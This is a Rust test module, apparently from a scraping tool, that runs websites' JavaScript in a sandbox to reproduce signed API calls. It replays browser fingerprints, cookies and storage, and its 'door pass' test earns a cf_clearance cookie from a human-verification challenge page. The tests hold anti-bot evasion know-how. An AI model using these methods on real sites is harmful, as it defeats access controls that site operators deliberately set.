                    "body": ex.response_body.unwrap_or_default(),
                })
                .to_string(),
            )
        }
        Err(why) => {
            if std::env::var_os("UNBROWSE_SIGN_DEBUG").is_some() {
                eprintln!("   [sign] the page asked {}: {why}", req.url);
            }
            refused(&why)
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn request(method: &str, url: &str, body: Option<&str>) -> Request {
        Request { method: method.into(), url: url.parse().unwrap(), exchange: 0, headers: vec![], body: body.map(|b| b.as_bytes().to_vec()) }
    }

    /// A page whose own code asks for what it was asked (its query in the URL), signs that call, and sends it: the
    /// sandbox reads the signed call back. Nothing here knows the site — this is the page's scripts and its URL.
    #[test]
    fn a_bundles_own_signed_call_is_read_back() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (function () {
                var q = new URLSearchParams(location.search).get('q') || '';
                var body = JSON.stringify({ q: q });
                var sig = 'sig-' + btoa(body) + '-7';
                fetch('/api/search', { method: 'POST', headers: { 'content-type': 'application/json', 'x-sig': sig }, body: body });
            })();
        "#.into())];
        let asked = request("POST", "https://shop.example/api/search", Some(r#"{"q":"kettle"}"#));
        let signed = sign_with(Some("node"), 200, &bundle, "https://shop.example/search?q=kettle", &asked, "", &Storage::default(), "", &serde_json::Value::Null, None).expect("the page's signed call");
        assert_eq!(signed.url, "https://shop.example/api/search");
        assert_eq!(signed.body.as_deref(), Some(&b"{\"q\":\"kettle\"}".to_vec()[..]));
        let sig = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-sig")).map(|(_, v)| v.as_str());
        assert_eq!(sig, Some("sig-eyJxIjoia2V0dGxlIn0=-7"), "{:?}", signed.headers);
        assert!(signed.headers.iter().any(|(k, v)| k.eq_ignore_ascii_case("content-type") && v == "application/json"));
    }

    /// A bundle that reads what the page had in front of it — a key in `localStorage`, a nonce in the cookie — signs
    /// with them: the bridge puts the session's storage and the jar back before the page's code runs, because a
    /// signature over state the page never saw is a signature for another page.
    #[test]
    fn the_pages_own_storage_and_cookies_are_in_front_of_it_when_it_signs() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (function () {
                var key = localStorage.getItem('sign_key') || 'missing';
                var nonce = (document.cookie.split('; ').find(function (c) { return c.indexOf('nid=') === 0; }) || 'nid=none').slice(4);
                document.cookie = 'seen=1';
                fetch('/api/search', { method: 'POST', headers: { 'x-sig': key + ':' + nonce + ':' + document.cookie.indexOf('seen=1') }, body: '{}' });
            })();
        "#.into())];
        let storage = Storage { local: [("sign_key".to_string(), "k-9".to_string())].into(), session: Default::default() };
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let signed = sign_with(Some("node"), 200, &bundle, "https://shop.example/search", &asked, "sid=1; nid=n-7", &storage, "", &serde_json::Value::Null, None).expect("the page's signed call");
        let sig = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-sig")).map(|(_, v)| v.as_str()).unwrap_or_default();
        // The key and the nonce are what the page had in front of it; the last part says the page wrote a cookie of
        // its own and could read it back (an offset into the jar, never -1).
        let at = sig.strip_prefix("k-9:n-7:").unwrap_or_else(|| panic!("{sig}: {:?}", signed.headers));
        assert!(at.parse::<i64>().is_ok_and(|i| i >= 0), "the page's own cookie is writable: {sig}");
    }

    /// A bundle that reads the page itself (a `<meta>` token, a config `<script>` the page carried) signs with what it
    /// finds: the bridge gives the page's scripts the page the walk saw, not an empty document.
    #[test]
    fn the_page_the_walk_saw_is_in_front_of_the_scripts_when_they_sign() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (function () {
                var meta = document.querySelector('meta[name="csrf-token"]');
                var cfg = document.getElementById('cfg');
                var token = meta ? meta.content : 'none';
                var build = cfg ? JSON.parse(cfg.textContent).build : 'none';
                fetch('/api/search', { method: 'POST', headers: { 'x-token': token, 'x-build': build }, body: '{}' });
            })();
        "#.into())];
        let html = r#"<html><head><meta name="csrf-token" content="m-1"></head><body><script id="cfg" type="application/json">{"build":"b-2"}</script></body></html>"#;
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let signed = sign_with(Some("node"), 200, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), html, &serde_json::Value::Null, None).expect("the page's signed call");
        let got = |name: &str| signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case(name)).map(|(_, v)| v.as_str());
        assert_eq!(got("x-token"), Some("m-1"));
        assert_eq!(got("x-build"), Some("b-2"));
    }


    /// The page's own code reported the browser: a producer that hashes a canvas drawing, reads a WebGL parameter or
    /// asks the screen and navigator gets the walk's browser back, not a generic shim's, so the token it signs is
    /// consistent with the client that presents it.
    #[test]
    fn the_browser_the_page_saw_is_in_front_of_its_scripts() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (function () {
                var c = document.createElement('canvas'); var u = c.toDataURL();
                var gl = c.getContext('webgl'); var vendor = gl.getParameter(37445) || '';
                fetch('/api/search', { method: 'POST', headers: { 'x-fp': u + '|' + vendor + '|' + screen.width + '|' + navigator.hardwareConcurrency }, body: '{}' });
            })();
        "#.into())];
        let fp = serde_json::json!({
            "canvas": ["data:image/png;base64,AAAA"],
            "webgl": {"37445": "Apple GPU"},
            "screen": {"width": 1440, "height": 900},
            "cores": 10
        });
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let signed = sign_with(Some("node"), 200, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &fp, None).expect("the page's signed call");
        let sig = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-fp")).map(|(_, v)| v.as_str()).unwrap_or_default();
        assert_eq!(sig, "data:image/png;base64,AAAA|Apple GPU|1440|10", "{:?}", signed.headers);
    }

    /// The client hints the browser reported: a producer that reads the platform, the brand list, or awaits the
    /// high-entropy API signs with the walk's own answer — the same hints the transport sends on the wire.
    #[test]
    fn the_client_hints_a_browser_reports_are_the_walks() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (async function () {
                var d = navigator.userAgentData;
                var hi = await d.getHighEntropyValues(['architecture']);
                fetch('/api/search', { method: 'POST', headers: { 'x-hints': d.platform + '|' + d.brands.length + '|' + hi.architecture }, body: '{}' });
            })();
        "#.into())];
        let fp = serde_json::json!({ "uaData": { "brands": [{ "brand": "Chromium", "version": "156" }], "mobile": false, "platform": "macOS" } });
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &fp, None).expect("the page's signed call");
        let got = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-hints")).map(|(_, v)| v.as_str());
        assert_eq!(got, Some("macOS|1|x86"), "{:?}", signed.headers);
    }


    /// A page's script fetches while it signs: the node answers it (the caller here), and the script signs with what
    /// came back. The sandbox never makes the request itself, so the fetch leaves as the client the token is bound to.
    #[test]
    fn a_script_that_fetches_while_it_signs_gets_the_nodes_answer() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (async function () {
                var r = await fetch('/api/config', { method: 'GET' });
                var c = await r.json();
                fetch('/api/search', { method: 'POST', headers: { 'x-key': c.key }, body: '{}' });
            })();
        "#.into())];
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let seen = std::cell::RefCell::new(Vec::new());
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            seen.borrow_mut().push(r.url.path().to_string());
            if r.url.path() == "/api/config" {
                Ok(crate::trace::Exchange {
                    method: "GET".into(),
                    url: r.url.clone(),
                    request_headers: vec![],
                    request_body: None,
                    status: 200,
                    response_headers: vec![("content-type".into(), "application/json".into())],
                    response_body: Some(r#"{"key":"K7"}"#.into()),
                    response_mime: "application/json".into(),
                    resource_type: None,
                    main_frame: None,
                })
            } else {
                Err("not asked".into())
            }
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net)).expect("the page's signed call");
        let key = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-key")).map(|(_, v)| v.as_str());
        assert_eq!(key, Some("K7"), "the script signed with what the node answered: {:?}", seen.borrow());
    }


    /// A chunk the page loads again that the route already carries runs from the route, not through the node: a
    /// browser reads its cache between calls, and a call reads its own code. Only a chunk the route lacks is fetched.
    #[test]
    fn a_chunk_the_route_carries_is_not_fetched_again() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![
            (
                "https://shop.example/boot.js".into(),
                r#"
                    const s = document.createElement('script');
                    s.src = '/lazy.js';
                    document.head.appendChild(s);
                "#.into(),
            ),
            (
                "https://shop.example/lazy.js".into(),
                r#"
                    setTimeout(function () {
                      const x = new XMLHttpRequest();
                      x.open('POST', '/api/search');
                      x.setRequestHeader('x-key', 'from-the-route');
                      x.send('{}');
                    }, 0);
                "#.into(),
            ),
        ];
        let html = r#"<html><head><script src="/boot.js"></script></head><body></body></html>"#;
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let seen = std::cell::RefCell::new(Vec::new());
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            seen.borrow_mut().push(r.url.path().to_string());
            Err("the route carries every chunk the page names".into())
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), html, &serde_json::Value::Null, Some(&mut net)).expect("the page's signed call");
        let key = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-key")).map(|(_, v)| v.as_str());
        assert_eq!(key, Some("from-the-route"));
        // The page's own call goes to the node, as every call does; its code does not.
        assert!(!seen.borrow().iter().any(|p| p.ends_with(".js")), "fetched a chunk the route carried: {:?}", seen.borrow());
    }

    /// The platform a page's producer may stand on is the engine's, not a stub: a wasm module compiles and an
    /// offscreen canvas is the one the page drew. A bundle that checks them signs with the truth.
    #[test]
    fn the_platform_a_bundle_reaches_for_is_there() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (function () {
                var wasm = WebAssembly.validate(new Uint8Array([0,97,115,109,1,0,0,0]));
                var c = new OffscreenCanvas(2, 2);
                fetch('/api/search', { method: 'POST', headers: { 'x-wasm': String(wasm), 'x-canvas': c.toDataURL() }, body: '{}' });
            })();
        "#.into())];
        let fp = serde_json::json!({ "canvas": ["data:image/png;base64,ZZZ"] });
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let signed = sign_with(Some("node"), 200, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &fp, None).expect("the page's signed call");
        let got = |n: &str| signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case(n)).map(|(_, v)| v.as_str());
        assert_eq!(got("x-wasm"), Some("true"));
        assert_eq!(got("x-canvas"), Some("data:image/png;base64,ZZZ"));
    }


    /// A bundle whose producer lives in a lazily loaded chunk: the import is fetched over the same line as a fetch,
    /// run in the sandbox, and its exports sign the call. This is the case that used to fall to the page bridge.
    #[test]
    fn a_chunk_loaded_lazily_is_fetched_and_run() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (async function () {
                var m = await import('/producer.js');
                fetch('/api/search', { method: 'POST', headers: { 'x-sig': m.sign('k'), 'x-meta': __ubMeta.url }, body: '{}' });
            })();
        "#.into())];
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            if r.url.path() == "/producer.js" {
                Ok(crate::trace::Exchange {
                    method: "GET".into(),
                    url: r.url.clone(),
                    request_headers: vec![],
                    request_body: None,
                    status: 200,
                    response_headers: vec![("content-type".into(), "text/javascript".into())],
                    response_body: Some("self.sign = function (v) { return 'sig-' + v; };".into()),
                    response_mime: "text/javascript".into(),
                    resource_type: None,
                    main_frame: None,
                })
            } else {
                Err("not asked".into())
            }
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net)).expect("the page's signed call");
        let got = |n: &str| signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case(n)).map(|(_, v)| v.as_str());
        assert_eq!(got("x-sig"), Some("sig-k"), "{:?}", signed.headers);
        assert_eq!(got("x-meta"), Some("https://shop.example/search"));
        assert!(signed.modules.iter().any(|m| m.ends_with("/producer.js")), "the chunk is traced: {:?}", signed.modules);
    }

    /// A chunk bigger than the line's own buffer arrives whole: a page's entry bundle is megabytes, and one cut short
    /// reads to the page as a failed import, so it never reaches the call it signs.
    #[test]
    fn a_chunk_bigger_than_the_lines_buffer_arrives_whole() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (async function () {
                var m = await import('/producer.js');
                fetch('/api/search', { method: 'POST', headers: { 'x-sig': m.sign('k') }, body: '{}' });
            })();
        "#.into())];
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let chunk = format!("/* {} */ self.sign = function (v) {{ return 'sig-' + v; }};", "x".repeat(4 * 1024 * 1024));
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            if r.url.path() == "/producer.js" {
                Ok(crate::trace::Exchange {
                    method: "GET".into(),
                    url: r.url.clone(),
                    request_headers: vec![],
                    request_body: None,
                    status: 200,
                    response_headers: vec![("content-type".into(), "text/javascript".into())],
                    response_body: Some(chunk.clone()),
                    response_mime: "text/javascript".into(),
                    resource_type: None,
                    main_frame: None,
                })
            } else {
                Err("not asked".into())
            }
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net)).expect("the page's signed call");
        let got = |n: &str| signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case(n)).map(|(_, v)| v.as_str());
        assert_eq!(got("x-sig"), Some("sig-k"), "{:?}", signed.headers);
    }


    /// An ES module chunk: evaluated as a module (its dependencies linked through the same line), and its exports sign
    /// the call. This is the other half of the lazily loaded chunk.
    #[test]
    fn an_es_module_chunk_is_evaluated_as_a_module() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (async function () {
                var m = await import('/producer.mjs');
                fetch('/api/search', { method: 'POST', headers: { 'x-sig': m.sign('k') }, body: '{}' });
            })();
        "#.into())];
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            if r.url.path() == "/producer.mjs" {
                Ok(crate::trace::Exchange {
                    method: "GET".into(), url: r.url.clone(), request_headers: vec![], request_body: None, status: 200,
                    response_headers: vec![("content-type".into(), "text/javascript".into())],
                    response_body: Some("export function sign(v) { return 'esm-' + v; }".into()),
                    response_mime: "text/javascript".into(), resource_type: None, main_frame: None,
                })
            } else { Err("not asked".into()) }
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net)).expect("the page's signed call");
        let sig = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-sig")).map(|(_, v)| v.as_str());
        assert_eq!(sig, Some("esm-k"), "{:?}", signed.headers);
    }

    /// A page that declares its initial chunks (loadable's `__LOADABLE_REQUIRED_CHUNKS__`) expects their modules to be
    /// evaluated before the first render. Here the page's own callback only signs if the initial chunk's module has
    /// run, and the harness must have run it from the runtime's graph — not by name, and not after the event.
    #[test]
    fn a_declared_initial_chunk_is_evaluated_before_the_pages_events() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let html = r#"<html><head><script id="__LOADABLE_REQUIRED_CHUNKS__" type="application/json">["main"]</script></head><body>
            <script>
              (function () {
                var installed = {}, cache = {}, factories = {};
                function req(id) { if (cache[id]) return cache[id].exports; var m = cache[id] = { exports: {} }; factories[id](m, m.exports, req); return m.exports; }
                req.m = factories; req.c = cache; req.o = function (o, k) { return Object.prototype.hasOwnProperty.call(o, k); };
                var arr = self.__LOADABLE_LOADED_CHUNKS__ = [];
                var callback = function (prev, payload) {
                  var ids = payload[0] || [], mods = payload[1] || {}, run = payload[2];
                  if (ids.some(function (id) { return installed[id] !== 0; })) { for (var k in mods) if (req.o(mods, k)) factories[k] = mods[k]; if (run) run(req); }
                  for (var i = 0; i < ids.length; i++) installed[ids[i]] = 0;
                  if (prev) prev(payload);
                  return req;
                };
                arr.push = callback.bind(null, arr.push.bind(arr));
                arr.push([["main"], { 1: function (e, t, n) { window.__initialReady = true; } }]);
              })();
            </script>
            <script>
              document.addEventListener('DOMContentLoaded', function () {
                if (window.__initialReady) fetch('/api/search', { method: 'POST', headers: { 'x-warm': 'yes' }, body: '{}' });
              });
            </script>
        </body></html>"#;
        let bundle: Bundle = vec![];
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let mut net = |_: &Request| -> Result<crate::trace::Exchange, String> { Err("not asked".into()) };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), html, &serde_json::Value::Null, Some(&mut net)).expect("the page's signed call");
        let warm = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-warm")).map(|(_, v)| v.as_str());
        assert_eq!(warm, Some("yes"), "{:?}", signed.headers);
    }

    /// One boot answers every signed step the page makes: the run returns all of the page's calls, so a route with
    /// two of them does not load the page twice.
    #[test]
    fn one_boot_returns_every_call_the_page_makes() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            fetch('/api/one', { method: 'POST', body: '{}' });
            fetch('/api/two', { method: 'POST', body: '{}' });
        "#.into())];
        let targets = vec![("POST".to_string(), "/api/one".to_string()), ("POST".to_string(), "/api/two".to_string())];
        let mut net = |_: &Request| -> Result<crate::trace::Exchange, String> { Err("not asked".into()) };
        let calls = sign_page(&bundle, "https://shop.example/search", "", &Storage::default(), "", &serde_json::Value::Null, &[], Some(&mut net), &targets).expect("one boot");
        let mut paths: Vec<&str> = calls.iter().map(|c| c.url.rsplit('/').next().unwrap_or_default()).collect();
        paths.sort();
        assert_eq!(paths, vec!["one", "two"], "both signed steps come from one boot: {:?}", calls.iter().map(|c| &c.url).collect::<Vec<_>>());
    }

    /// A `<script type="module">` runs as a module, not as a classic script: its top-level bindings are its own and
    /// its imports link through the page's line. A bundler's vendor chunk is a module with no exports of its own, and
    /// running it as a classic script leaves its bindings undefined (Etsy's vendor read a document alias it never got).
    #[test]
    fn a_module_script_runs_in_its_own_scope_and_links_its_imports() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://shop.example/one.js".into(), r#"
            import { x } from '/two.js';
            const document = undefined;
            fetch('/api/search', { method: 'POST', headers: { 'x-module': x }, body: '{}' });
        "#.into())];
        let html = r#"<html><head><script type="module" src="/one.js"></script></head><body>page</body></html>"#;
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            if r.url.path() == "/two.js" {
                Ok(crate::trace::Exchange {
                    method: "GET".into(), url: r.url.clone(), request_headers: vec![], request_body: None, status: 200,
                    response_headers: vec![("content-type".into(), "text/javascript".into())],
                    response_body: Some("export const x = 'm';".into()), response_mime: "text/javascript".into(),
                    resource_type: None, main_frame: None,
                })
            } else {
                Err("not asked".into())
            }
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), html, &serde_json::Value::Null, Some(&mut net)).expect("the module's signed call");
        let got = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-module")).map(|(_, v)| v.as_str());
        assert_eq!(got, Some("m"), "{:?}", signed.headers);
    }

    /// A challenge page's own proof: its script computes a value, sends it, and writes the clearance the site answers
    /// with into its cookie jar. A door pass reads the page's scripts and hands back the cookie it earned.
    #[test]
    fn a_door_pass_returns_the_cookie_its_page_earned() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://shop.example/check.js".into(), r#"
            document.cookie = 'cf_clearance=earned; path=/';
            fetch('/verify', { method: 'POST', headers: { 'x-proof': 'p1' }, body: '{}' });
        "#.into())];
        let html = r#"<html><head><script src="/check.js"></script></head><body>Verifying you are human</body></html>"#;
        let mut asked = false;
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            if r.url.path() == "/verify" {
                asked = true;
                Ok(crate::trace::Exchange {
                    method: "POST".into(), url: r.url.clone(), request_headers: vec![], request_body: None, status: 200,
                    response_headers: vec![("set-cookie".into(), "session=ok; Path=/".into())],
                    response_body: Some("{}".into()), response_mime: "application/json".into(), resource_type: None, main_frame: None,
                })
            } else {
                Err("not asked".into())
            }
        };
        let run = door_pass(&bundle, "https://shop.example/", "", &Storage::default(), html, &serde_json::Value::Null, Some(&mut net)).expect("the page ran");
        assert!(asked, "the page's proof was sent: {:?}", run.calls.iter().map(|c| c.url.clone()).collect::<Vec<_>>());
        assert!(run.cookies.iter().any(|(k, v)| k == "cf_clearance" && v == "earned"), "{:?}", run.cookies);
    }

    /// A stylesheet the page inserts answers its `load`: a bundler treats a CSS chunk like a script chunk and waits on
    /// it before rendering the next thing, so an unanswered `<link>` aborts the page's own data call (trip.com's
    /// flight list stopped on `ChunkLoadError: Loading CSS chunk list-csr-gateway-flight-list failed`, 2026-11-11).
    #[test]
    fn a_stylesheet_the_page_inserts_answers_its_load() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (function () {
                var link = document.createElement('link');
                link.rel = 'stylesheet';
                link.href = '/chunk.css';
                link.onload = function () {
                    fetch('/api/call', { method: 'POST', headers: { 'x-css': 'loaded' }, body: '{}' });
                };
                document.head.appendChild(link);
            })();
        "#.into())];
        let asked = request("POST", "https://shop.example/api/call", Some("{}"));
        let mut net = |_r: &Request| -> Result<crate::trace::Exchange, String> { Err("not asked".into()) };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net)).expect("the page's signed call");
        let said = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-css")).map(|(_, v)| v.as_str());
        assert_eq!(said, Some("loaded"), "the stylesheet's load let the page go on: {:?}", signed.headers);
    }

    /// A tracker that wraps the XHR answer by descriptor (`Object.getOwnPropertyDescriptor(XMLHttpRequest.prototype,
    /// 'response')`) finds both halves — and the page still works through them. Etsy's consent script stopped on
    /// exactly this read when the answer's fields were plain instance properties (2026-11-11).
    #[test]
    fn a_page_that_wraps_the_xhr_answer_finds_its_accessors() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (function () {
                var proto = XMLHttpRequest.prototype;
                ['readyState', 'status', 'responseText', 'response', 'responseType'].forEach(function (n) {
                    var d = Object.getOwnPropertyDescriptor(proto, n);
                    if (!d || typeof d.get !== 'function' || typeof d.set !== 'function') throw new Error(n + ' is not an accessor');
                });
                var x = new XMLHttpRequest();
                x.open('GET', '/warm');
                // The wrapper's own write path: a value set through the accessor reads back through it.
                x.responseType = 'json';
                if (x.responseType !== 'json') throw new Error('responseType did not round-trip: ' + x.responseType);
                x.send(null);
                fetch('/api/call', { method: 'POST', headers: { 'x-answer': String(x.responseType) }, body: '{}' });
            })();
        "#.into())];
        let asked = request("POST", "https://shop.example/api/call", Some("{}"));
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            if r.url.path() == "/warm" {
                Ok(crate::trace::Exchange {
                    method: "GET".into(), url: r.url.clone(), request_headers: vec![], request_body: None, status: 200,
                    response_headers: vec![("content-type".into(), "application/json".into())],
                    response_body: Some("{\"warm\":true}".into()), response_mime: "application/json".into(),
                    resource_type: None, main_frame: None,
                })
            } else {
                Err("not asked".into())
            }
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net)).expect("the page's signed call");
        let said = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-answer")).map(|(_, v)| v.as_str());
        assert_eq!(said, Some("json"), "the wrapper wrote and read the answer through its accessors: {:?}", signed.headers);
    }

    /// A page's script that asks for a document of its own (`new DOMImplementation().createHTMLDocument`) gets one and
    /// goes on to its call: a consent or polyfill script that throws on the constructor aborts the page's boot before
    /// its own module graph runs (etsy.com's airgap.js, 2026-11-11).
    #[test]
    fn a_page_that_asks_for_a_dom_implementation_gets_one() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (function () {
                var doc = new DOMImplementation().createHTMLDocument('probe');
                if (!doc || !doc.createElement) throw new Error('no document from the implementation');
                doc.createElement('div');
                fetch('/api/call', { method: 'POST', headers: { 'x-implementation': doc.title }, body: '{}' });
            })();
        "#.into())];
        let asked = request("POST", "https://shop.example/api/call", Some("{}"));
        let mut net = |_r: &Request| -> Result<crate::trace::Exchange, String> { Err("not asked".into()) };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net)).expect("the page's signed call");
        let said = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-implementation")).map(|(_, v)| v.as_str());
        assert_eq!(said, Some("probe"), "the document the page made is a document: {:?}", signed.headers);
    }

    /// A page that reads a server-sent stream the way Trip's does (`response.body.getReader()`) and makes the call that
    /// follows it. The bridge answer may lose the content-type; the body says what it is, and the stream is readable.
    #[test]
    fn a_page_can_read_a_server_sent_stream_and_make_the_call_after_it() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (async function () {
                var r = await fetch('/sse', { method: 'GET' });
                if (!r.body || !r.body.getReader) throw new Error('no stream body');
                if (r.headers.get('content-type') !== 'text/event-stream') throw new Error('content-type ' + r.headers.get('content-type'));
                var reader = r.body.getReader(), text = '';
                for (;;) { var step = await reader.read(); if (step.done) break; text += new TextDecoder().decode(step.value); }
                fetch('/api/call', { method: 'POST', headers: { 'x-sse': text.trim() }, body: '{}' });
            })();
        "#.into())];
        let asked = request("POST", "https://shop.example/api/call", Some("{}"));
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            if r.url.path() == "/sse" {
                Ok(crate::trace::Exchange {
                    method: "GET".into(), url: r.url.clone(), request_headers: vec![], request_body: None, status: 200,
                    // The header is missing on purpose: the body says it is an event stream.
                    response_headers: vec![],
                    response_body: Some("data: {\"a\":1}\n\n".into()), response_mime: String::new(),
                    resource_type: None, main_frame: None,
                })
            } else {
                Err("not asked".into())
            }
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net)).expect("the page's signed call");
        let sse = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-sse")).map(|(_, v)| v.as_str());
        assert_eq!(sse, Some("data: {\"a\":1}"), "the stream was read and the call after it made: {:?}", signed.headers);
    }

    /// A worker: its own script, its own global, the same line to the node; a message it posts back signs the call.
    #[test]
    fn a_workers_message_signs_the_call() {
        if !available() {
            eprintln!("no signing runtime on this machine: the sandbox is skipped");
            return;
        }
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), r#"
            (function () {
                var w = new Worker('/worker.js');
                w.onmessage = function (e) {
                    fetch('/api/search', { method: 'POST', headers: { 'x-w': e.data }, body: '{}' });
                };
                w.postMessage('hello');
            })();
        "#.into())];
        let asked = request("POST", "https://shop.example/api/search", Some("{}"));
        let mut net = |r: &Request| -> Result<crate::trace::Exchange, String> {
            if r.url.path() == "/worker.js" {
                Ok(crate::trace::Exchange {
                    method: "GET".into(), url: r.url.clone(), request_headers: vec![], request_body: None, status: 200,
                    response_headers: vec![("content-type".into(), "text/javascript".into())],
                    response_body: Some("self.onmessage = function (e) { self.postMessage('w-' + e.data); };".into()),
                    response_mime: "text/javascript".into(), resource_type: None, main_frame: None,
                })
            } else { Err("not asked".into()) }
        };
        let signed = sign_with(Some("node"), 12000, &bundle, "https://shop.example/search", &asked, "", &Storage::default(), "", &serde_json::Value::Null, Some(&mut net)).expect("the page's signed call");
        let got = signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-w")).map(|(_, v)| v.as_str());
        assert_eq!(got, Some("w-hello"), "{:?}", signed.headers);
    }

    /// A worker's `importScripts`: the scripts it names are fetched over the same line as its own, run in the order it
